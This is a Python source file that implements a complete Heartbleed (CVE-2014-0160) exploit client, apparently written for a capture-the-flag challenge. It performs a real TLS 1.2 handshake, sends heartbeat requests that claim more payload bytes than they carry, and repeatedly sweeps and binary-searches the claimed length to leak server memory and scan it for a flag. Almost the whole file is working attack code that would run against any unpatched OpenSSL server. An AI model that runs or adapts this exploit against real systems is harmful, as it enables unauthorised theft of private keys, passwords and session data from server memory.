"""
heartbleed.py -- a from-scratch TLS 1.2 Heartbleed (CVE-2014-0160) client.

This is the tool for the "My heart only bleeds for you" challenge. It completes
a real TLS 1.2 handshake (RSA key exchange + AES-128-GCM), then sends a
Heartbeat request whose claimed payload length is larger than the payload it
actually sent, and reads the server's over-read reply. Pure standard library:
RSA PKCS#1 v1.5 and the TLS PRF/GCM come from tlslib / advcrypto.

The trick in one line: the server echoes back `claimed` bytes starting right
after the 3-byte heartbeat header, without checking that many bytes were sent.

Usage (library):
    import heartbleed
    leaks = heartbleed.sweep("host", 4433, sni="legacy.cns.local")
    print(heartbleed.leak_flag(leaks))
"""

from __future__ import annotations
import os, socket, struct, time, re

import advcrypto as A
import tlslib as T

VER = b"\x03\x03"
CIPHERS = bytes.fromhex("009c00ff")   # AES128-GCM preferred, then SCSV


# ---- low-level crypto helpers ----------------------------------------------

def pkcs1v15_encrypt(n: int, e: int, msg: bytes) -> bytes:
    """RSA PKCS#1 v1.5 encryption of a short message (the TLS premaster)."""
    k = (n.bit_length() + 7) // 8
    ps_len = k - 3 - len(msg)
    if ps_len < 8:
        raise ValueError("message too long for this modulus")
    ps = bytearray()
    while len(ps) < ps_len:
        b = os.urandom(1)[0]
        if b:
            ps.append(b)
    em = b"\x00\x02" + bytes(ps) + b"\x00" + msg
    return pow(int.from_bytes(em, "big"), e, n).to_bytes(k, "big")


def _record(ctype: int, payload: bytes, version: bytes = None) -> bytes:
    version = version or b"\x03\x03"
    return bytes([ctype]) + version + struct.pack(">H", len(payload)) + payload


# ---- TLS 1.2 client ---------------------------------------------------------

class TLSClient:
    """Minimal TLS 1.2 RSA/GCM client good enough to reach the heartbeat stage."""

    def __init__(self, host, port, sni=None, timeout=10, ciphers=None):
        self.host, self.port, self.sni = host, port, sni
        self.ciphers = ciphers or CIPHERS
        self.sock = socket.create_connection((host, port), timeout=timeout)
        self.sock.settimeout(timeout)
        self.buf = b""
        self.cr = None
        self.sr = None
        self.keys = {}
        self.cseq = 0
        self.sseq = 0
        self.mode = "GCM"
        self.transcript = b""

    # -- raw record IO --------------------------------------------------------
    def _send_record(self, ctype, payload, version=b"\x03\x03"):
        self.sock.sendall(_record(ctype, payload, version))

    def _recv_record(self, timeout=None):
        if timeout is not None:
            self.sock.settimeout(timeout)
        hdr = self._recv_exact(5)
        if hdr is None:
            return None, None
        ctype = hdr[0]
        ln = int.from_bytes(hdr[3:5], "big")
        data = self._recv_exact(ln)
        return ctype, data

    def _recv_exact(self, n):
        while len(self.buf) < n:
            try:
                chunk = self.sock.recv(65535)
            except socket.timeout:
                return None
            if not chunk:
                return None
            self.buf += chunk
        out, self.buf = self.buf[:n], self.buf[n:]
        return out

    # -- handshake ------------------------------------------------------------
    def handshake(self):
        self.cr = os.urandom(32)
        ch = T.build_client_hello(self.cr, server_name=self.sni, ciphers=self.ciphers)
        self.transcript += ch
        self._send_record(T.CT_HANDSHAKE, ch, b"\x03\x01")

        server_hs, cert_der, suite = b"", None, None
        while True:
            ctype, data = self._recv_record()
            if ctype is None:
                raise RuntimeError("connection closed during handshake")
            if ctype == T.CT_ALERT:
                raise RuntimeError("TLS alert: %s" % data.hex())
            if ctype != T.CT_HANDSHAKE:
                continue
            server_hs += data
            # parse all complete handshake messages seen so far
            while len(server_hs) >= 4:
                mt = server_hs[0]
                ln = int.from_bytes(server_hs[1:4], "big")
                if len(server_hs) < 4 + ln:
                    break
                msg = server_hs[:4 + ln]
                server_hs = server_hs[4 + ln:]
                self.transcript += msg
                if mt == T.HND_SERVER_HELLO:
                    shp = T.parse_server_hello(msg[4:])
                    self.sr = shp["random"]
                    suite = shp["suite"]
                elif mt == T.HND_CERTIFICATE:
                    cert_der = T.first_certificate(msg[4:])
                elif mt == T.HND_SERVER_HELLO_DONE:
                    self._finish_handshake(cert_der, suite)
                    return suite

    def _finish_handshake(self, cert_der, suite):
        if cert_der is None:
            raise RuntimeError("no certificate from server")
        n, e = T.cert_public_numbers(cert_der)
        pm = b"\x03\x03" + os.urandom(46)
        enc = pkcs1v15_encrypt(n, e, pm)
        cke = b"\x10" + (len(enc) + 2).to_bytes(3, "big") + struct.pack(">H", len(enc)) + enc
        self.transcript += cke
        self._send_record(T.CT_HANDSHAKE, cke)

        master = T.master_secret(pm, self.cr, self.sr, VER)
        self.keys = T.key_block(master, self.cr, self.sr, suite, VER)
        if self.keys["cipher"] not in ("AESGCM", "AES"):
            raise RuntimeError("unsupported cipher %s" % T.cipher_name(suite))
        self.mode = "GCM" if self.keys["cipher"] == "AESGCM" else "CBC"

        # ChangeCipherSpec + Finished
        self._send_record(T.CT_CHANGE_CIPHER_SPEC, b"\x01", b"\x03\x03")
        cfin = T.prf(VER, master, b"client finished",
                     __import__("hashlib").sha256(self.transcript).digest(), 12)
        fin_msg = b"\x14" + (12).to_bytes(3, "big") + cfin
        self._send_encrypted(T.CT_HANDSHAKE, fin_msg)
        self.transcript += fin_msg

        # read server CCS then its Finished (first encrypted record, seq 0)
        while True:
            ctype, data = self._recv_record()
            if ctype is None:
                raise RuntimeError("connection closed before Finished")
            if ctype == T.CT_CHANGE_CIPHER_SPEC:
                continue
            if ctype == T.CT_HANDSHAKE:
                self._decrypt_record(ctype, data)   # advance the server seq
                break
            raise RuntimeError("unexpected record during Finished: %d" % ctype)

    # -- encrypted records ----------------------------------------------------
    def _send_encrypted(self, ctype, payload):
        if getattr(self, "mode", "GCM") == "CBC":
            mac = T._mac(self.keys["client_mac"], self.keys["mac"], self.cseq,
                         ctype, VER, payload)
            body = T.tls_pad(payload + mac)
            iv = os.urandom(16)
            rec = iv + A.aes_cbc_enc(self.keys["client_key"], iv, body, pad=False)
        else:
            rec = T.tls_gcm_encrypt_record(self.keys["client_key"], self.keys["client_iv"],
                                           self.cseq, ctype, VER, payload)
        self.cseq += 1
        self._send_record(ctype, rec, b"\x03\x03")

    def _decrypt_record(self, ctype, data):
        """Decrypt one encrypted record with the server's keys (seq = self.sseq)."""
        if getattr(self, "mode", "GCM") == "CBC":
            iv, body = data[:16], data[16:]
            pt = A.aes_cbc_dec(self.keys["server_key"], iv, body)
            pt = T.tls_unpad(pt)
            mac_len = self.keys["mac_len"]
            content = pt[:-mac_len] if mac_len else pt
        else:
            content = T.tls_gcm_decrypt_record(self.keys["server_key"],
                                               self.keys["server_iv"], data,
                                               self.sseq, ctype, VER)
        self.sseq += 1
        return content

    def _recv_encrypted(self, timeout=None):
        ctype, data = self._recv_record(timeout=timeout)
        if ctype is None:
            return None, None
        return ctype, self._decrypt_record(ctype, data)

    # -- heartbeat ------------------------------------------------------------
    def heartbeat(self, claimed: int, payload: bytes = b"", padding: int = 0,
                  timeout=4):
        """Send a heartbeat claiming `claimed` payload bytes and return the
        plaintext response message (or None on a broken/reset connection)."""
        hb = bytes([T.HB_REQUEST]) + struct.pack(">H", claimed) + payload + b"\x00" * padding
        self._send_encrypted(T.CT_HEARTBEAT, hb)
        ctype, pt = self._recv_encrypted(timeout=timeout)
        if ctype == T.CT_HEARTBEAT:
            return pt
        return None

    def close(self):
        try:
            self.sock.close()
        except OSError:
            pass


# ---- high-level attack drivers ---------------------------------------------

def leak_once(host, port, claimed, sni=None, payload=b"", padding=0,
              connect_timeout=10, read_timeout=4, ciphers=None):
    """One fresh handshake + one heartbeat. Returns the decrypted heartbeat
    response, or None. Fresh connection per request keeps the server happy."""
    try:
        c = TLSClient(host, port, sni=sni, timeout=connect_timeout, ciphers=ciphers)
        c.handshake()
        out = c.heartbeat(claimed, payload, padding, timeout=read_timeout)
        c.close()
        return out
    except (OSError, RuntimeError, ValueError, IndexError):
        return None


def sweep(host, port, sni=None, lo=1, hi=0x54, step=1, rounds=1,
          flag_only=False, verbose=True):
    """Sweep the claimed length from `hi` down to `lo`, collecting the leaked
    bytes of each successful heartbeat. Returns a list of raw leak buffers.

    Why high-to-low: many vulnerable builds allocate a fixed response buffer and
    reset the connection for absurd lengths, so start near the edge and back off.
    With no payload/padding the leak starts immediately after the 3-byte header."""
    leaks = []
    for _ in range(rounds):
        for claimed in range(hi, lo - 1, -step):
            pt = leak_once(host, port, claimed, sni=sni)
            if pt is None:
                continue
            # response = type(1) len(2) payload(payload+padding+leak)
            body = pt[3:]
            leak = body
            if leak:
                leaks.append((claimed, leak))
            if verbose:
                f = A.find_flag(body)
                print("  claimed=%#x -> %d bytes%s" % (claimed, len(leak),
                      ("  FLAG %s" % f) if f else ""))
            if flag_only and A.find_flag(body):
                return leaks
    return leaks


def leak_flag(leaks):
    """Search all collected leak buffers for a flag."""
    for _, leak in leaks:
        m = A.find_flag(leak)
        if m:
            return m
    return None


def best_leak(leaks):
    """Return the longest leak buffer we collected (for eyeballing)."""
    return max((l for _, l in leaks), key=len, default=b"")


def hunt(host, port, sni=None, max_claimed=0x4000, verbose=True):
    """Full Heartbleed hunt: find the largest claimed length that still answers,
    then hammer it and scan every reply for a flag. This is the general-purpose
    driver behind solve_heartbleed.py."""
    # 1) find the crash edge by doubling then binary search (bounded)
    lo, hi = 1, max_claimed
    safe = 0
    c = max(0x40, 1)
    while c <= max_claimed:
        pt = leak_once(host, port, c, sni=sni)
        if pt is not None:
            safe = c
            if verbose:
                print("[*] claimed=%#x -> leak %d bytes" % (c, len(pt) - 3))
            c *= 2
        else:
            hi = c
            break
    if verbose:
        print("[*] largest lenient length bounded by %#x (last good %#x)" % (hi, safe))

    leaks = []
    # 2) wide sweep under the edge, high to low
    for claimed in range(min(hi - 1, max_claimed), 0, -1):
        pt = leak_once(host, port, claimed, sni=sni)
        if pt is None:
            continue
        body = pt[3:]
        leaks.append((claimed, body))
        f = A.find_flag(body)
        if f:
            if verbose:
                print("[+] FLAG at claimed=%#x: %s" % (claimed, f))
            return {"flag": f, "leaks": leaks, "claimed": claimed}
        # stop early once we are clearly past the interesting window
        if verbose and claimed % 8 == 0:
            print("  claimed=%#x  best_leak=%dB" % (claimed, len(best_leak(leaks))))
    return {"flag": leak_flag(leaks), "leaks": leaks, "claimed": None}


# ---- self-test --------------------------------------------------------------

if __name__ == "__main__":
    print("heartbleed self-test")
    # PKCS#1 v1.5 roundtrip with a generated key (skipped if cryptography absent)
    try:
        from cryptography.hazmat.primitives.asymmetric import rsa
        k = rsa.generate_private_key(public_exponent=65537, key_size=1024)
        nums = k.private_numbers()
        n = nums.public_numbers.n
        e = nums.public_numbers.e
        d = nums.d
        msg = b"\x03\x03" + b"\xaa" * 46
        enc = pkcs1v15_encrypt(n, e, msg)
        dec = pow(int.from_bytes(enc, "big"), d, n).to_bytes((n.bit_length() + 7) // 8, "big")
        assert dec[0:2] == b"\x00\x02" and dec.endswith(msg), dec[:8]
    except ImportError:
        print("  (cryptography missing; skipping PKCS#1 roundtrip)")
    # heartbeat framing
    hb = T.heartbeat_msg(1, b"AB", padding_len=0)
    assert hb == b"\x01\x00\x02AB"
    t, payload, pad = T.heartbeat_parse(b"\x02\x00\x04ABCD")
    assert (t, payload, pad) == (2, b"ABCD", b"")
    print("  all asserts passed")
